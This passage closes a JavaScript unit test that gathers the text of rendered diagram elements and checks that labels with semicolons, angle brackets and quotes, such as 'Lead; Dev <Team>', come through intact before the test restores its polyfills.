      const allSeqText = Array.from(w2.querySelectorAll("text"))
        .map((t) => t.textContent || "")
        .join(" | ");
      expect(allSeqText).toContain('Ops; Admin #1 <v2> "Portal" Line2');
      expect(allSeqText).toContain("Lead; Dev <Team>");
    } finally {
      restorePolyfills();
    }
  });
});

